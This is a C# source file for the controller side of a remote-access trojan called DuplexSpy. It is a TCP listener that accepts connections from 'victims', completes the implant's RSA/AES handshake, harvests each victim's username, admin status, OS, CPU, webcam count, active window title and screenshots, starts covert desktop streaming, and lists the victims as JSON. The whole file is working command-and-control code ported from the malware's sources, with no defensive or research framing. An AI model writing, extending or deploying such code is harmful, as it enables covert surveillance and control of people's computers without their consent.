// ============================================================================
// Portal.Crypto.cs -- Phase 1: DuplexSpy C2 bridge (Portal side).
// Compiled together with Portal.cs into Portal.exe (tools\build-all.ps1).
// C# 5-safe syntax only (Framework csc v4.0.30319, no tuples/interpolation).
//
// Ported from verified sources on disk:
//   Payload.Common\clsCrypto.cs                          AES-CBC/PKC7 + RSA-4096 helpers (verbatim)
//   Payload.Common\clsDSP.cs                             wire framing [cmd u8][param u8][int32 len LE][msg]
//   DuplexSpy.Server\DuplexSpyCS\clsTcpListener.cs       server handshake state machine (steps 0..4)
//   DuplexSpy.Payload\winClient48\Form1.cs               victim side: Received(), SendInfo(), DesktopStart()
//
// Wire protocol recap (all verified against the sources above):
//   accept            -> server sends (1,0, UTF8(b64(pubXml)))          [RSA public key]
//   victim knock      -> (1,0, "Hello")                                 ignored
//   victim key exch   -> (1,1, RSA("keyB64|ivB64"))                      server stores AES key/IV
//   challenge         -> server (1,2, UTF8(b64(AES(challenge))))          random 32 chars (C2 config bRandom=1,length=32)
//   victim response   -> (1,3, UTF8(b64(AES(b64(RSA(challenge))))))       verified against challengeText
//   confirm           -> server encSend(1,4,"1") + encSend(2,1,date "F") victim starts SendInfo loop
//   info stream       -> (2,0) AES'd "info|onlineID|user|admin|os||cpu|monitors|webcams|b64title|screenshotB64"
//   desktop           -> server encSend(2,0,"desktop|init")  -> victim replies monitor list
//                        server encSend(2,0,"desktop|start|<device>,W,H")
//                        frames (2,0) AES'd "desktop|start|" + b64(PNG) + "|" + timestamp
// ============================================================================
using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Security.Cryptography;
using System.Threading;

// ---------------------------------------------------------------------------
// Verbatim port of Payload.Common\clsCrypto.cs.
// ---------------------------------------------------------------------------
static class PortalCrypto
{
    static int rsa_keySize = 4096;
    static int aes_keySize = 256;
    static int block_size = 128;

    public static string[] CreateRSAKey()
    {
        RSACryptoServiceProvider rsa = new RSACryptoServiceProvider();
        rsa.KeySize = rsa_keySize;
        string publicKey = rsa.ToXmlString(false);
        string privateKey = rsa.ToXmlString(true);
        return new string[] { publicKey, privateKey };
    }

    public static byte[] RSAEncrypt(string data, string publicKey)
    {
        RSACryptoServiceProvider rsa = new RSACryptoServiceProvider();
        rsa.KeySize = rsa_keySize;
        rsa.FromXmlString(publicKey);
        return rsa.Encrypt(Encoding.UTF8.GetBytes(data), false);
    }

    public static byte[] RSADecrypt(byte[] data, string privateKey)
    {
        RSACryptoServiceProvider rsa = new RSACryptoServiceProvider();
        rsa.KeySize = rsa_keySize;
        rsa.FromXmlString(privateKey);
        return rsa.Decrypt(data, false);
    }

    public static string AESEncrypt(string plain_text, byte[] key, byte[] iv)
    {
        byte[] cipher_bytes = null;
        using (Aes aes = Aes.Create())
        {
            aes.Mode = CipherMode.CBC;
            aes.KeySize = aes_keySize;
            aes.BlockSize = block_size;
            aes.Key = key;
            aes.IV = iv;
            ICryptoTransform encryptor = aes.CreateEncryptor(aes.Key, aes.IV);
            using (MemoryStream ms = new MemoryStream())
            {
                using (CryptoStream cs = new CryptoStream(ms, encryptor, CryptoStreamMode.Write))
                {
                    using (StreamWriter sw = new StreamWriter(cs))
                    {
                        sw.Write(plain_text);
                    }
                }
                cipher_bytes = ms.ToArray();
            }
        }
        return Convert.ToBase64String(cipher_bytes);
    }

    public static string AESDecrypt(byte[] cipher_bytes, byte[] key, byte[] iv)
    {
        string plain_text = null;
        using (Aes aes = Aes.Create())
        {
            aes.Mode = CipherMode.CBC;
            aes.KeySize = aes_keySize;
            aes.BlockSize = block_size;
            aes.Key = key;
            aes.IV = iv;
            ICryptoTransform decryptor = aes.CreateDecryptor(aes.Key, aes.IV);
            using (MemoryStream ms = new MemoryStream(cipher_bytes))
            {
                using (CryptoStream cs = new CryptoStream(ms, decryptor, CryptoStreamMode.Read))
                {
                    using (StreamReader sr = new StreamReader(cs))
                    {
                        plain_text = sr.ReadToEnd();
                    }
                }
            }
        }
        return plain_text;
    }
}

// ---------------------------------------------------------------------------
// Port of Payload.Common\clsDSP.cs framing: 6-byte header + message.
// ---------------------------------------------------------------------------
static class DspFrame
{
    public const int HEADER_SIZE = 6;

    public static byte[] Build(byte cmd, byte param, byte[] msg)
    {
        int mlen = (msg == null) ? 0 : msg.Length;
        var buf = new byte[HEADER_SIZE + mlen];
        buf[0] = cmd;
        buf[1] = param;
        Buffer.BlockCopy(BitConverter.GetBytes(mlen), 0, buf, 2, 4); // int32 LE
        if (mlen > 0) Buffer.BlockCopy(msg, 0, buf, HEADER_SIZE, mlen);
        return buf;
    }
}

// ---------------------------------------------------------------------------
// One connected victim: handshake state + latest decoded frame.
// ---------------------------------------------------------------------------
sealed class DspVictim
{
    public TcpClient client;
    public NetworkStream stream;
    public string ip = "";
    public int port;
    public string id = "";                 // ip:port label

    public string pubKeyXml = "";
    public string privKeyXml = "";
    public byte[] aesKey;
    public byte[] aesIv;
    public string challengeText = "";
    public string state = "handshake";     // handshake | ready

    // info stream fields (SendInfo packet)
    public string onlineId = "";
    public string user = "";
    public string adminFlag = "";
    public string osName = "";
    public string cpu = "";
    public int monitors;
    public int webcams;
    public string activeTitle = "";

    // latest frame store (byte[] replaced wholesale under frameGate)
    public readonly object frameGate = new object();
    public byte[] framePng;
    public long frameSeq;
    public long frames;
    public DateTime lastFrameUtc = DateTime.MinValue;

    public long bytesIn;
    public long bytesOut;
    public DateTime connectedUtc = DateTime.UtcNow;

    public readonly object sendGate = new object();
}

// ---------------------------------------------------------------------------
// DSP C2 bridge: TCP listener on 5001, handshake, frame store, JSON views.
// Portal.Main wires OnLog and starts Run() on a background thread.
// ---------------------------------------------------------------------------
static class DspBridge
{
    public const int Port = 5001;
    const int MAX_MSG = 64 * 1024 * 1024;   // sanity cap for a declared msg length

    static readonly List<DspVictim> victims = new List<DspVictim>();
    static readonly object gate = new object();
    static volatile bool running;

    public static Action<string> OnLog;     // set by Portal.Main -> Program.Log

    internal static void Log(string m)
    {
        var h = OnLog;
        if (h != null) h(m);
    }

    // C2 config.ini [Crypto] bRandom=1 length=32 -- random challenge per victim.
    public static string RandomChallenge(int length)
    {
        const string chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        var rnd = new Random();
        var sb = new StringBuilder(length);
        for (int i = 0; i < length; i++) sb.Append(chars[rnd.Next(chars.Length)]);
        return sb.ToString();
    }

    public static void Run()
    {
        try
        {
            var listener = new TcpListener(IPAddress.Any, Port);
            listener.Start();
            running = true;
            Log("listening on :" + Port);
            while (true)
            {
                TcpClient c;
                try { c = listener.AcceptTcpClient(); }
                catch { Thread.Sleep(100); continue; }
                var t = new Thread(HandleVictim);
                t.IsBackground = true;
                t.Start(c);
            }
        }
        catch (Exception ex)
        {
            running = false;
            Log("listener failed: " + ex.Message);
        }
    }

    public static bool IsRunning { get { return running; } }

    // ------------------------- send helpers ------------------------------
    static void SendFrame(DspVictim v, int cmd, int param, byte[] msg)
    {
        lock (v.sendGate)
        {
            var framed = DspFrame.Build((byte)cmd, (byte)param, msg);
            v.stream.Write(framed, 0, framed.Length);
            v.bytesOut += framed.Length;
        }
    }

    static void EncSend(DspVictim v, int cmd, int param, string text)
    {
        string enc = PortalCrypto.AESEncrypt(text, v.aesKey, v.aesIv);
        SendFrame(v, cmd, param, Encoding.UTF8.GetBytes(enc));
    }

    static void StoreFrame(DspVictim v, byte[] png)
    {
        lock (v.frameGate)
        {
            v.framePng = png;               // immutable snapshot handed to readers
            v.frameSeq++;
            v.frames++;
            v.lastFrameUtc = DateTime.UtcNow;
        }
    }

    public static bool TryGetLatestFrame(out byte[] png, out long seq)
    {
        png = null; seq = -1;
        DspVictim best = null;
        lock (gate)
        {
            foreach (DspVictim v in victims)
                if (v.framePng != null && (best == null || v.lastFrameUtc > best.lastFrameUtc))
                    best = v;
        }
        if (best != null)
        {
            lock (best.frameGate)
            {
                png = best.framePng;
                seq = best.frameSeq;
            }
        }
        return best != null;
    }

    // ------------------------- victim connection --------------------------
    static void HandleVictim(object arg)
    {
        var c = (TcpClient)arg;
        var v = new DspVictim();
        try
        {
            v.client = c;
            v.stream = c.GetStream();
            var ep = c.Client.RemoteEndPoint as IPEndPoint;
            if (ep != null) { v.ip = ep.Address.ToString(); v.port = ep.Port; }
            v.id = v.ip + ":" + v.port;

            lock (gate) victims.Add(v);
            Log("accepted " + v.id);

            // step 0: RSA keypair, publish public key to the victim.
            var keys = PortalCrypto.CreateRSAKey();
            v.pubKeyXml = keys[0];
            v.privKeyXml = keys[1];
            SendFrame(v, 1, 0, Encoding.UTF8.GetBytes(Convert.ToBase64String(Encoding.UTF8.GetBytes(v.pubKeyXml))));

            // packet reassembly buffer (offset-based; compacted after each pass)
            var buf = new byte[65536];
            int len = 0;
            bool badLen = false;

            while (!badLen)
            {
                if (len == buf.Length) Array.Resize(ref buf, buf.Length * 2);
                int n;
                try { n = v.stream.Read(buf, len, buf.Length - len); }
                catch { break; }                       // socket died -> victim gone
                if (n <= 0) break;                     // EOF
                len += n;
                v.bytesIn += n;

                int pos = 0;
                while (len - pos >= DspFrame.HEADER_SIZE)
                {
                    byte cmd = buf[pos];
                    byte param = buf[pos + 1];
                    int dlen = BitConverter.ToInt32(buf, pos + 2);
                    if (dlen < 0 || dlen > MAX_MSG) { badLen = true; break; }
                    if (len - pos - DspFrame.HEADER_SIZE < dlen) break; // incomplete: wait for more bytes

                    var msg = new byte[dlen];
                    Buffer.BlockCopy(buf, pos + DspFrame.HEADER_SIZE, msg, 0, dlen);
                    try { ProcessPacket(v, cmd, param, msg); }
                    catch (Exception ex) { Log("packet " + v.id + ": " + ex.Message); }

                    pos += DspFrame.HEADER_SIZE + dlen;
                }
                if (pos > 0)
                {
                    Buffer.BlockCopy(buf, pos, buf, 0, len - pos);
                    len -= pos;
                }
            }

            lock (gate) victims.Remove(v);
            try { c.Close(); } catch { }
            Log("disconnected " + v.id + " frames=" + v.frames + " in=" + v.bytesIn + " out=" + v.bytesOut);
        }
        catch
        {
            lock (gate) victims.Remove(v);
            try { c.Close(); } catch { }
        }
    }

    // ------------------------- packet dispatch -----------------------------
    static void ProcessPacket(DspVictim v, byte cmd, byte param, byte[] msg)
    {
        if (cmd == 1) // KEY EXCHANGE / control
        {
            if (param == 0) return;                   // knock "Hello" -- ignored

            if (param == 1) // RSA("keyB64|ivB64") -> store AES key/IV, send challenge
            {
                string dec = Encoding.UTF8.GetString(PortalCrypto.RSADecrypt(msg, v.privKeyXml));
                string[] kv = dec.Split('|');
                if (kv.Length >= 2)
                {
                    v.aesKey = Convert.FromBase64String(kv[0]);
                    v.aesIv = Convert.FromBase64String(kv[1]);
                    v.challengeText = RandomChallenge(32);
                    string cipherB64 = PortalCrypto.AESEncrypt(v.challengeText, v.aesKey, v.aesIv);
                    SendFrame(v, 1, 2, Encoding.UTF8.GetBytes(cipherB64));
                    Log("key exchange ok " + v.id + ", challenge sent");
                }
                return;
            }

            if (param == 3) // AES(b64(RSA(challenge))) -> verify, confirm, request monitors
            {
                string inner = Encoding.UTF8.GetString(msg);                       // b64 of AES ciphertext
                string encData = PortalCrypto.AESDecrypt(Convert.FromBase64String(inner), v.aesKey, v.aesIv);
                string plain = Encoding.UTF8.GetString(PortalCrypto.RSADecrypt(Convert.FromBase64String(encData), v.privKeyXml));
                if (plain == v.challengeText)
                {
                    EncSend(v, 1, 4, "1");                                          // victim starts SendInfo loop
                    EncSend(v, 2, 1, DateTime.Now.ToString("F"));                  // latency stamp
                    v.state = "ready";
                    Log("handshake OK " + v.id);
                    EncSend(v, 2, 0, "desktop|init");                               // monitor list -> size desktop|start
                }
                else Log("challenge mismatch " + v.id);
                return;
            }
            return; // param 4 (AES reset) etc. -- victim side just restarts SendInfo

        }

        if (cmd == 2 && param == 0) // decoded command stream FROM the victim
        {
            string dec = PortalCrypto.AESDecrypt(Convert.FromBase64String(Encoding.UTF8.GetString(msg)), v.aesKey, v.aesIv);
            string[] parts = dec.Split('|');

            if (parts[0] == "info") // SendInfo packet: info|id|user|admin|os||cpu|monitors|webcams|b64title|screenshotB64
            {
                if (parts.Length >= 2) v.onlineId = parts[1];
                if (parts.Length >= 3) v.user = parts[2];
                if (parts.Length >= 4) v.adminFlag = parts[3];
                if (parts.Length >= 5) v.osName = parts[4];
                if (parts.Length >= 7) { int m; if (int.TryParse(parts[6], out m)) v.monitors = m; }
                if (parts.Length >= 8) { int w; if (int.TryParse(parts[7], out w)) v.webcams = w; }
                if (parts.Length >= 10 && parts[9].Length > 0)
                {
                    try { v.activeTitle = Encoding.UTF8.GetString(Convert.FromBase64String(parts[9])); }
                    catch { v.activeTitle = parts[9]; }
                }
                // screenshot fallback: only until dedicated desktop|start frames arrive
                if (parts.Length >= 11 && parts[10].Length > 0)
                {
                    lock (v.frameGate)
                    {
                        if (v.frames == 0)
                        {
                            try { StoreFrame(v, Convert.FromBase64String(parts[10])); }
                            catch { }
                        }
                    }
                }
                return;
            }

            if (parts[0] == "desktop" && parts.Length >= 3)
            {
                if (parts[1] == "init") // "\\.\DISPLAY1,0,0,1920,1080+..." -> start first screen stream
                {
                    foreach (string mon in parts[2].Split('+'))
                    {
                        string[] f = mon.Split(',');
                        if (f.Length >= 5)
                        {
                            int w, h;
                            if (int.TryParse(f[3], out w) && int.TryParse(f[4], out h) && w > 0 && h > 0)
                            {
                                EncSend(v, 2, 0, "desktop|start|" + f[0] + "," + w + "," + h);
                                Log("desktop start " + v.id + " -> " + f[0] + " " + w + "x" + h);
                                break;
                            }
                        }
                    }
                }
                else if (parts[1] == "start" || parts[1] == "screenshot")
                {
                    try { StoreFrame(v, Convert.FromBase64String(parts[2])); }
                    catch { }
                }
            }
            // other victim responses: ignored in phase 1
            return;
        }

        // cmd==2 param==1 (latency reply), cmd==3 param==0 (implant stream): ignored in phase 1.
    }

    // ------------------------- JSON views ----------------------------------
    static string JsonEsc(string s)
    {
        if (s == null) return "";
        var sb = new StringBuilder(s.Length + 16);
        foreach (char ch in s)
        {
            if (ch == '"') sb.Append("\\\"");
            else if (ch == '\\') sb.Append("\\\\");
            else if (ch == '\r' || ch == '\n' || ch == '\t') { sb.Append('\\').Append(ch); }
            else if (ch < ' ') sb.Append("\\u").Append(((int)ch).ToString("x4"));
            else sb.Append(ch);
        }
        return sb.ToString();
    }

    static string VictimFieldsJson(DspVictim v, bool compact)
    {
        var sb = new StringBuilder();
        if (compact)
        {
            sb.Append("{\"ip\":\"").Append(JsonEsc(v.ip))
              .Append("\",\"id\":\"").Append(JsonEsc(v.onlineId.Length > 0 ? v.onlineId : v.id))
              .Append("\",\"user\":\"").Append(JsonEsc(v.user))
              .Append("\",\"os\":\"").Append(JsonEsc(v.osName))
              .Append("\",\"state\":\"").Append(v.state)
              .Append("\",\"frames\":").Append(v.frames).Append('}');
            return sb.ToString();
        }
        sb.Append("{\"ip\":\"").Append(JsonEsc(v.ip)).Append('"')
          .Append(",\"port\":").Append(v.port)
          .Append(",\"id\":\"").Append(JsonEsc(v.onlineId.Length > 0 ? v.onlineId : v.id)).Append('"')
          .Append(",\"user\":\"").Append(JsonEsc(v.user)).Append('"')
          .Append(",\"admin\":\"").Append(JsonEsc(v.adminFlag)).Append('"')
          .Append(",\"os\":\"").Append(JsonEsc(v.osName)).Append('"')
          .Append(",\"cpu\":\"").Append(JsonEsc(v.cpu)).Append('"')
          .Append(",\"monitors\":").Append(v.monitors)
          .Append(",\"webcams\":").Append(v.webcams)
          .Append(",\"title\":\"").Append(JsonEsc(v.activeTitle)).Append('"')
          .Append(",\"state\":\"").Append(v.state).Append('"')
          .Append(",\"frames\":").Append(v.frames)
          .Append(",\"bytesIn\":").Append(v.bytesIn)
          .Append(",\"bytesOut\":").Append(v.bytesOut)
          .Append(",\"lastFrameUtc\":\"").Append(v.lastFrameUtc.ToString("yyyy-MM-dd HH:mm:ss")).Append('"')
          .Append(",\"connectedUtc\":\"").Append(v.connectedUtc.ToString("yyyy-MM-dd HH:mm:ss")).Append('"')
          .Append('}');
        return sb.ToString();
    }

    public static string VictimsJson()
    {
        var sb = new StringBuilder();
        sb.Append("{\"listening\":").Append(running ? "true" : "false")
          .Append(",\"port\":").Append(Port).Append(",\"victims\":[");
        lock (gate)
        {
            bool first = true;
            foreach (DspVictim v in victims)
            {
                if (!first) sb.Append(',');
                first = false;
                sb.Append(VictimFieldsJson(v, false));
            }
        }
        sb.Append("]}");
        return sb.ToString();
    }

    // compact form embedded into /api/state by Portal.StateJson()
    public static string StateCompact()
    {
        var sb = new StringBuilder();
        sb.Append("{\"port\":").Append(Port)
          .Append(",\"listening\":").Append(running ? "true" : "false")
          .Append(",\"victims\":[");
        lock (gate)
        {
            bool first = true;
            foreach (DspVictim v in victims)
            {
                if (!first) sb.Append(',');
                first = false;
                sb.Append(VictimFieldsJson(v, true));
            }
        }
        sb.Append("]}");
        return sb.ToString();
    }
}
